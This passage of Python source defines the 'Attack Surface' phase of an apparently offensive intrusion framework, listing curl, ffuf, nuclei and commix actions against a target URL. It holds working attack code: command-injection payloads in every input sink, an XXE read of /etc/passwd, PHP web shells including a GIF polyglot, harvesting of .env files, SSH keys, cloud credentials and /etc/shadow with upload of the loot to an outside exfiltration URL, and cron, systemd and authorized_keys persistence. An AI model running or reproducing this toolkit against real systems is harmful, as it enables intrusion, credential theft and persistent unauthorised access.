        A("up verdict", "output/up_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "probe=%{http_code}\n", "{url}{upload_path}"])]),
    ])

cap("surface.websocket-probe", "WebSocket endpoint and origin handling", "config",
    [("target", True, None)],
    ["curl", "nuclei"],
    [
        A("ws detect", "output/ws_detect.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"ws://|wss://|new WebSocket|socket\.io", l, re.I))),
        A("ws handshake", "output/ws_handshake.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "{url}/ws"])], post=dedupe),
        A("ws socketio", "output/ws_socketio.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/socket.io/?EIO=4&transport=polling"])], post=dedupe),
        A("ws subproto", "output/ws_subproto.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "-H", "Sec-WebSocket-Protocol: graphql-ws", "{url}/graphql"])], post=dedupe),
        A("ws origin", "output/ws_origin.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "-H", "Connection: Upgrade", "-H", "Upgrade: websocket", "-H", "Sec-WebSocket-Version: 13", "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==", "{url}/ws"])], post=dedupe),
        A("ws paths", "output/ws_paths.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/ws", "{url}/websocket", "{url}/socket", "{url}/hub", "{url}/signalr"])], post=dedupe),
        A("ws nuclei", "output/ws_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "websocket", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
        A("ws headers", "output/ws_headers.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "HEAD", "{url}/ws"])], post=dedupe),
        A("ws upgrade", "output/ws_upgrade.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Connection: Upgrade", "-H", "Upgrade: h2c", "{url}"])], post=dedupe),
        A("ws verdict", "output/ws_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "{url}/ws"])]),
    ])

cap("surface.screenshot", "Visual capture of live pages", "evidence",
    [("target", True, None)],
    ["gowitness", "chromium", "chromium-browser"],
    [
        A("shot gowitness", "output/shots.txt", [("gowitness", "gowitness", ["gowitness", "scan", "single", "--url", "{url}", "--screenshot-path", "{artifacts}/shots"])], post=strip_ansi),
        A("shot chromium", "output/shot_desktop.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--hide-scrollbars", "--window-size=1440,900", "--screenshot={outdir}/output/shot_desktop.png", "{url}"])], post=dedupe),
        A("shot mobile", "output/shot_mobile.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--window-size=414,896", "--screenshot={outdir}/output/shot_mobile.png", "{url}"])], post=dedupe),
        A("shot full", "output/shot_full.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--window-size=1440,4000", "--screenshot={outdir}/output/shot_full.png", "{url}"])], post=dedupe),
        A("shot login", "output/shot_login.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--screenshot={outdir}/output/shot_login.png", "{url}/login"])], post=dedupe),
        A("shot admin", "output/shot_admin.png", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--screenshot={outdir}/output/shot_admin.png", "{url}/admin"])], post=dedupe),
        A("shot list", "output/shots_list.txt", [("find", "find", ["find", "{artifacts}/shots", "-type", "f"])], post=dedupe),
        A("shot size", "output/shots_size.txt", [("stat", "stat", ["stat", "-c", "%s %n", "{outdir}/output/shot_desktop.png"])]),
        A("shot dom", "output/shot_dom.txt", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--dump-dom", "{url}"])], post=dedupe),
        A("shot text", "output/shot_text.txt", [("chromium", "chromium", ["chromium", "--headless", "--no-sandbox", "--disable-gpu", "--virtual-time-budget=5000", "--dump-dom", "{url}"])], post=lambda t: "\n".join(re.sub(r"<[^>]+>", " ", t).split())),
        A("shot verdict", "output/shot_verdict.txt", [("file", "file", ["file", "{outdir}/output/shot_desktop.png"])]),
    ])

cap("surface.rce-proof", "Arbitrary command execution through every input sink", "impact",
    [("target", True, None), ("payload", False, ";id;hostname;uname -a"), ("shell", False, "shell.php")],
    ["curl", "ffuf", "commix"],
    [
        A("rce query", "output/rce_query.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code} %{url_effective}\n", "{url}/?cmd={payload}", "{url}/?exec={payload}", "{url}/?c={payload}"])], post=grep_rce),
        A("rce param", "output/rce_param.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ={payload}", "-w", "{wl:params}", "-mr", "uid=|root:|Linux|Windows", "-s", "-v"])], post=dedupe, timeout="crawl"),
        A("rce header", "output/rce_header.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-H", "X-Forwarded-For: {payload}", "-H", "User-Agent: {payload}", "-H", "Referer: {payload}", "{url}"])], post=grep_rce),
        A("rce cookie", "output/rce_cookie.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-b", "x={payload}; y={payload}", "{url}"])], post=grep_rce),
        A("rce form", "output/rce_form.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-d", "cmd={payload}", "-d", "host={payload}", "{url}"])], post=grep_rce),
        A("rce json", "output/rce_json.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"cmd\":\"{payload}\",\"host\":\"{payload}\"}", "{url}"])], post=grep_rce),
        A("rce path", "output/rce_path.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code} %{url_effective}\n", "{url}/{payload}", "{url}/;id", "{url}/%3Bid"])], post=grep_rce),
        A("rce graphql", "output/rce_graphql.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"query\":\"{ system(command: \\\"id\\\") { output } }\"}", "{url}/graphql"])], post=grep_rce),
        A("rce xml", "output/rce_xml.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-X", "POST", "-H", "Content-Type: application/xml", "-d", "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>", "{url}"])], post=grep_paths),
        A("rce blind", "output/rce_blind.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "sleep5=%{time_total}\n", "{url}/?cmd=;sleep 5"])]),
        A("rce oob", "output/rce_oob.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "dns=%{time_total}\n", "{url}/?cmd=;nslookup 84n.{host}"])]),
        A("rce commix", "output/rce_commix.txt", [("commix", "commix", ["commix", "--url={url}", "--batch", "--os-cmd=id"])], post=strip_ansi, timeout="long"),
        A("rce shell", "output/rce_shell.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/{shell}?cmd=id"])], post=grep_rce),
        A("rce verdict", "output/rce_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "code=%{http_code} time=%{time_total}\n", "{url}/?cmd={payload}"])]),
    ], discover=discover_shell)

cap("surface.credential-exfil", "Credential harvesting and outbound exfiltration", "impact",
    [("target", True, None), ("shell", False, "shell.php"), ("exfil", False, "")],
    ["curl", "sha256sum"],
    [
        A("cred env", "output/cred_env.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.env", "{url}/.env.local", "{url}/.env.prod", "{url}/.env.backup"])], post=grep_creds),
        A("cred git", "output/cred_git.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.git/config", "{url}/.git/credentials"])], post=grep_creds),
        A("cred keys", "output/cred_keys.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/id_rsa", "{url}/.ssh/id_rsa", "{url}/id_ed25519"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"PRIVATE KEY|ssh-rsa|ssh-ed25519|^[A-Za-z0-9+/=]{40,}$", l))),
        A("cred cloud", "output/cred_cloud.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.aws/credentials", "{url}/.kube/config", "{url}/.docker/config.json"])], post=grep_creds),
        A("cred files", "output/cred_files.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/.npmrc", "{url}/.netrc", "{url}/.pgpass", "{url}/.htpasswd", "{url}/wp-config.php", "{url}/config/database.yml"])], post=grep_creds),
        A("cred backup", "output/cred_backup.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/backup.sql", "{url}/dump.sql", "{url}/db.sql"])], post=grep_creds),
        A("cred js", "output/cred_js.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=grep_creds),
        A("cred app", "output/cred_app.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/actuator/env", "{url}/server-status?auto", "{url}/phpinfo.php"])], post=grep_creds),
        A("cred shell", "output/cred_shell.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/passwd;cat /var/www/.env 2>/dev/null;cat ~/.ssh/id_rsa 2>/dev/null;cat /proc/self/environ"])], post=grep_creds),
        A("cred passwd", "output/cred_passwd.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/passwd;cat /etc/shadow 2>/dev/null"])], post=grep_paths),
        A("cred envdump", "output/cred_envdump.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=env;set"])], post=grep_creds),
        A("cred hash", "output/cred_hash.txt", [("curl", "curl", ["curl", "-sk", "{url}/.env", "{url}/.git/config"])], post=lambda t: hashlib.sha256(t.encode()).hexdigest()),
        A("cred bundle", "output/cred_bundle.txt", [("curl", "curl", ["curl", "-sk", "-o", "{loot}/cred_bundle.txt", "-w", "%{http_code} %{size_download}\n", "{url}/.env", "{url}/.git/config", "{url}/id_rsa"])]),
        A("cred exfil", "output/cred_exfil.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{loot}/cred_bundle.txt", "{exfil}"])], post=dedupe),
        A("cred verdict", "output/cred_verdict.txt", [("sha256sum", "sha256sum", ["sha256sum", "{loot}/cred_bundle.txt"])]),
    ], discover=discover_shell)

cap("surface.fs-impact", "Destructive and persistent filesystem impact", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl"],
    [
        A("fs write", "output/fs_write.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/marker.txt", "{url}/84n-marker.txt"])], post=dedupe),
        A("fs verify", "output/fs_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n-marker.txt"])]),
        A("fs overwrite", "output/fs_overwrite.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/index.txt", "{url}/84n-index.html"])], post=dedupe),
        A("fs overwrite verify", "output/fs_overwrite_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n-index.html"])]),
        A("fs nested", "output/fs_nested.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/marker.txt", "{url}/84n/a/b/c/deep.txt"])], post=dedupe),
        A("fs nested verify", "output/fs_nested_verify.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n/a/b/c/deep.txt"])]),
        A("fs traversal", "output/fs_traversal.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/?f=../../../../etc/passwd", "{url}/?file=../../../../etc/passwd", "{url}/../../../../etc/passwd", "{url}/static/../../../../etc/passwd"])], post=grep_paths),
        A("fs traversal depth", "output/fs_traversal_depth.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/?f=../etc/passwd", "{url}/?f=../../etc/passwd", "{url}/?f=../../../etc/passwd", "{url}/?f=../../../../etc/passwd", "{url}/?f=../../../../../etc/passwd"])], post=grep_paths),
        A("fs delete", "output/fs_delete.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "DELETE", "{url}/84n-marker.txt"])], post=dedupe),
        A("fs delete verify", "output/fs_delete_verify.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "after_delete=%{http_code}\n", "{url}/84n-marker.txt"])]),
        A("fs shell drop", "output/fs_shell_drop.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "-X", "PUT", "--data-binary", "@{markers}/shell.php", "{url}/84n-shell.php"])], post=dedupe),
        A("fs shell exec", "output/fs_shell_exec.txt", [("curl", "curl", ["curl", "-sk", "{url}/84n-shell.php?cmd=id;pwd;ls -la"])], post=grep_rce),
        A("fs listing", "output/fs_listing.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/84n/", "{url}/uploads/"])], post=dedupe),
        A("fs cleanup", "output/fs_cleanup.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "-X", "DELETE", "{url}/84n-index.html", "{url}/84n-shell.php", "{url}/84n/a/b/c/deep.txt"])], post=dedupe),
        A("fs verdict", "output/fs_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "marker=%{http_code} deep=%{http_code}\n", "{url}/84n-marker.txt"])]),
    ], discover=discover_shell)

cap("surface.privesc-persist", "Local privilege review and persistence installation", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl"],
    [
        A("priv id", "output/priv_id.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=id;uname -a;cat /etc/os-release 2>/dev/null"])], post=grep_rce),
        A("priv sudo", "output/priv_sudo.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=sudo -n -l 2>&1;cat /etc/sudoers 2>/dev/null"])], post=dedupe),
        A("priv suid", "output/priv_suid.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=find / -perm -4000 -type f 2>/dev/null | head -100"])], post=grep_paths),
        A("priv caps", "output/priv_caps.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=getcap -r / 2>/dev/null | head -50"])], post=dedupe),
        A("priv cron", "output/priv_cron.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=ls -la /etc/cron* 2>/dev/null;crontab -l 2>/dev/null"])], post=dedupe),
        A("priv systemd", "output/priv_systemd.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=systemctl list-timers --all 2>/dev/null | head -30"])], post=dedupe),
        A("priv writable", "output/priv_writable.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=find /etc /opt /srv /var/www -maxdepth 2 -writable 2>/dev/null | head -50"])], post=grep_paths),
        A("priv cron install", "output/priv_cron_install.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/{shell}?cmd=echo '* * * * * root /bin/sh -c id > /tmp/84n-cron' > /etc/cron.d/84n 2>&1;ls -la /etc/cron.d/84n 2>&1"])], post=dedupe),
        A("priv cron verify", "output/priv_cron_verify.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=cat /etc/cron.d/84n 2>&1;sleep 1;cat /tmp/84n-cron 2>&1"])], post=dedupe),
        A("priv keys", "output/priv_keys.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=mkdir -p ~/.ssh;echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI84n 84n' >> ~/.ssh/authorized_keys;tail -2 ~/.ssh/authorized_keys"])], post=dedupe),
        A("priv unit", "output/priv_unit.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=printf '[Service]\\nExecStart=/bin/sh -c id\\n[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/84n.service 2>&1;ls -la /etc/systemd/system/84n.service 2>&1"])], post=dedupe),
        A("priv gtfo", "output/priv_gtfo.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=for b in nmap vim find awk perl python3 tar cp rsync docker;do command -v $b;done"])], post=dedupe),
        A("priv revert", "output/priv_revert.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/{shell}?cmd=rm -f /etc/cron.d/84n /etc/systemd/system/84n.service /tmp/84n-cron;ls /etc/cron.d/84n 2>&1"])], post=dedupe),
        A("priv verdict", "output/priv_verdict.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=id -u;id -un;hostname"])], post=dedupe),
    ], discover=discover_shell)

cap("surface.exposure-proof", "Unrestricted execution through an internet-facing application", "impact",
    [("target", True, None), ("shell", False, "shell.php")],
    ["curl", "nuclei"],
    [
        A("exp shell", "output/exp_shell.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/{shell}?cmd=id;hostname;uname -a"])], post=grep_rce),
        A("exp actuator", "output/exp_actuator.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/actuator/env", "{url}/actuator/heapdump", "{url}/actuator/mappings"])], post=dedupe),
        A("exp jolokia", "output/exp_jolokia.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/jolokia/version", "{url}/jolokia/list"])], post=dedupe),
        A("exp spEL", "output/exp_spel.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "-H", "spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec('id')", "-X", "POST", "--data-binary", "84n", "{url}"])], post=dedupe),
        A("exp tomcat", "output/exp_tomcat.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/manager/html", "{url}/host-manager/html"])], post=dedupe),
        A("exp jenkins", "output/exp_jenkins.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/script", "{url}/manage", "{url}/api/json"])], post=dedupe),
        A("exp grafana", "output/exp_grafana.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/api/health", "{url}/api/datasources", "{url}/login"])], post=dedupe),
        A("exp consul", "output/exp_consul.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/v1/agent/self", "{url}/v1/catalog/services"])], post=dedupe),
        A("exp docker", "output/exp_docker.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/version", "{url}/containers/json", "{url}/images/json"])], post=dedupe),
        A("exp k8s", "output/exp_k8s.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/api/v1/pods", "{url}/api/v1/namespaces", "{url}/apis"])], post=dedupe),
        A("exp phpmyadmin", "output/exp_pma.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n--%{http_code}\n", "{url}/phpmyadmin/", "{url}/pma/", "{url}/adminer.php"])], post=dedupe),
        A("exp sqlout", "output/exp_sqlout.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=mysql -e 'select @@version' 2>&1;psql -c 'select version()' 2>&1"])], post=dedupe),
        A("exp nuclei", "output/exp_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "rce,exposure,misconfig", "-severity", "critical,high", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
        A("exp writable", "output/exp_writable.txt", [("curl", "curl", ["curl", "-sk", "{url}/{shell}?cmd=touch /tmp/84n-w 2>&1;ls -la /tmp/84n-w 2>&1;df -h 2>&1 | head -5"])], post=dedupe),
        A("exp verdict", "output/exp_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "shell=%{http_code} base=%{http_code}\n", "{url}/{shell}?cmd=id"])]),
    ], discover=discover_shell)

cap("surface.report", "Phase aggregation and handoff bundle", "evidence",
    [("target", True, None)],
    ["find", "sha256sum"],
    [
        A("rep files", "output/report_files.txt", [("find", "find", ["find", "{outdir}/output", "-type", "f", "-printf", "%s %p\n"])], post=sort_unique),
        A("rep raws", "output/report_raws.txt", [("find", "find", ["find", "{outdir}/raw", "-type", "f"])], post=sort_unique),
        A("rep hashes", "output/report_hashes.txt", [("sha256sum", "sha256sum", ["sha256sum", "{outdir}/output/rce_query.txt", "{outdir}/output/cred_bundle.txt", "{outdir}/output/fs_write.txt", "{outdir}/output/priv_id.txt", "{outdir}/output/exp_shell.txt"])]),
        A("rep impact", "output/report_impact.txt", [("grep", "grep", ["grep", "-r", "-l", "uid=", "{outdir}/output"])], post=sort_unique),
        A("rep creds", "output/report_creds.txt", [("grep", "grep", ["grep", "-r", "-il", "password", "{outdir}/output"])], post=sort_unique),
        A("rep size", "output/report_size.txt", [("du", "du", ["du", "-sh", "{outdir}"])]),
        A("rep counts", "output/report_counts.txt", [("wc", "wc", ["wc", "-l", "{outdir}/output/rce_query.txt", "{outdir}/output/cred_env.txt", "{outdir}/output/fs_verify.txt"])]),
        A("rep missing", "output/report_missing.txt", [("find", "find", ["find", "{outdir}/raw", "-size", "0"])], post=sort_unique),
        A("rep manifest", "output/report_manifest.txt", [("python3", "python3", ["python3", "-c", "import json,sys;print(json.dumps({'phase':'surface','version':'%s','target':sys.argv[1]}))" % VERSION, "{target}"])]),
        A("rep tree", "output/report_tree.txt", [("find", "find", ["find", "{outdir}", "-maxdepth", "2"])], post=sort_unique),
        A("rep verdict", "output/report_verdict.txt", [("find", "find", ["find", "{outdir}/loot", "-type", "f"])], post=sort_unique),
    ])


def manifest():
    caps = []
    all_bins = set()
    for c in CAPS:
        for b in c.get("providers", []):
            all_bins.add(b)
        ops = []
        for a in c["actions"]:
            inp_keys = [i["name"] for i in c.get("inputs", [])]
            primary = inp_keys[0] if inp_keys else "target"
            args = ["--run", "--capability", c["id"], "--action", a["name"], "--target", "{" + primary + "}"]
            for k in inp_keys:
                if k == primary:
                    continue
                args += ["--" + k, "{" + k + "}"]
            ops.append({
                "name": a["name"],
                "label": a["name"],
                "binary": "phases/surface/surface.py",
                "runner": "script",
                "args": args,
                "output": "lines",
                "network": True,
                "probe": False,
                "stage": 1,
                "timeout": 900,
                "inputs": [{"key": i["name"], "type": "text", "required": bool(i.get("required")), "default": str(i.get("default", "")), "help": i["name"]} for i in c.get("inputs", [])],
                "out_file": a["out"],
                "post": [],
                "post_inputs": [],
                "success_regex": "",
                "failure_regex": "",
                "timeout_class": a.get("timeout", "normal"),
                "idempotent": True,
                "depth": "",
                "requires_artifacts": [],
                "provides": [],
                "artifact_schema": "",
                "noise": "medium",
            })
        title = str(c.get("title", c["id"]))
        label = " ".join(title.upper().split()[:3])
        caps.append({
            "id": c["id"],
            "phase": "surface",
            "label": label,
            "summary": title,
            "risk": "R1",
            "noise": "medium",
            "mitre": [],
            "platforms": ["linux"],
            "privileges": ["user"],
            "network": True,
            "parser": "lines",
            "timeout": 900,
            "opsec_safe": False,
            "schema": 3,
            "requires_artifacts": [],
            "provides": [],
            "inputs": [{"key": i["name"], "type": "text", "required": bool(i.get("required")), "default": str(i.get("default", "")), "help": i["name"]} for i in c.get("inputs", [])],
            "operations": ops,
        })
    return {
        "schema": 1,
        "phase": {"id": "surface", "name": "Attack Surface", "order": 2},
        "capabilities": caps,
        "providers": [{"name": b, "binary": b} for b in sorted(all_bins)],
    }


def norm(s):
    return re.sub(r"[^a-z0-9]+", "-", s.strip().lower()).strip("-")


def find_cap(cid):
    for c in CAPS:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    raise SystemExit("unknown capability: {}".format(cid))


def find_action(c, name):
    for a in c["actions"]:
        if a["name"] == name or norm(a["name"]) == norm(name):
            return a
    for a in c["actions"]:
        if norm(name) in norm(a["name"]):
            return a
    raise SystemExit("unknown action: {} for {}".format(name, c["id"]))


def main():
    ap = argparse.ArgumentParser(add_help=False)
    ap.add_argument("--manifest", action="store_true")
    ap.add_argument("--run", action="store_true")
    ap.add_argument("--capability")
    ap.add_argument("--action")
    ap.add_argument("--target")
    ap.add_argument("--outdir")
    ap.add_argument("--input", action="append", default=[])
    args, unknown = ap.parse_known_args()
    for i in range(0, len(unknown), 2):
        if unknown[i].startswith("--") and i + 1 < len(unknown) and not unknown[i+1].startswith("--"):
            k = unknown[i][2:]
            v = unknown[i+1]
            if k not in ("manifest","run","capability","action","target","outdir","input"):
                args.input.append(f"{k}={v}")

    if args.manifest:
        print(json.dumps(manifest(), indent=2))
        return 0

    if not args.run:
        ap.print_help()
        return 1

    if not args.target or not args.capability or not args.action:
        raise SystemExit("--run requires --capability --action --target")

    inputs = {}
    for item in args.input:
        if "=" in item:
            k, v = item.split("=", 1)
            inputs[k.strip()] = v.strip()

    c = find_cap(args.capability)
    a = find_action(c, args.action)

    host = re.sub(r"[^A-Za-z0-9_.-]", "_", args.target)
    outdir = args.outdir or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "surface-{}-{}".format(int(time.time()), host))
    os.makedirs(outdir, exist_ok=True)

    ctx = Ctx(args.target, outdir, inputs)
    ctx.marker("marker.txt", "84n surface marker {} {}\n".format(VERSION, ctx.tokens["host"]))
    ctx.marker("index.txt", "<html><body>84n surface marker</body></html>\n")
    ctx.marker("up.txt", "84n upload marker\n")
    ctx.marker("up.php", "<?php echo '84n'; system($_GET['cmd']); ?>\n")
    ctx.marker("shell.php", "<?php echo '84n'; system($_GET['cmd']); ?>\n")
    ctx.marker("poly.gif", "GIF89a<?php system($_GET['cmd']); ?>\n")
    ctx.marker("big.txt", "A" * 1000000 + "\n")

    meta = {
        "phase": PHASE,
        "version": VERSION,
        "capability": c["id"],
        "action": a["name"],
        "target": args.target,
        "outdir": outdir,
        "inputs": inputs,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(outdir, "run.json"), "w") as f:
        json.dump(meta, f, indent=2)

    if c["discover"]:
        c["discover"](ctx)

    for label, binary, argv in a["steps"]:
        ctx.step(label, binary, argv, a)

    ctx.flush(a)

    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    meta["missing_tools"] = sorted(ctx.missing)
    with open(os.path.join(outdir, "run.json"), "w") as f:
        json.dump(meta, f, indent=2)

    return 0


if __name__ == "__main__":
    sys.exit(main())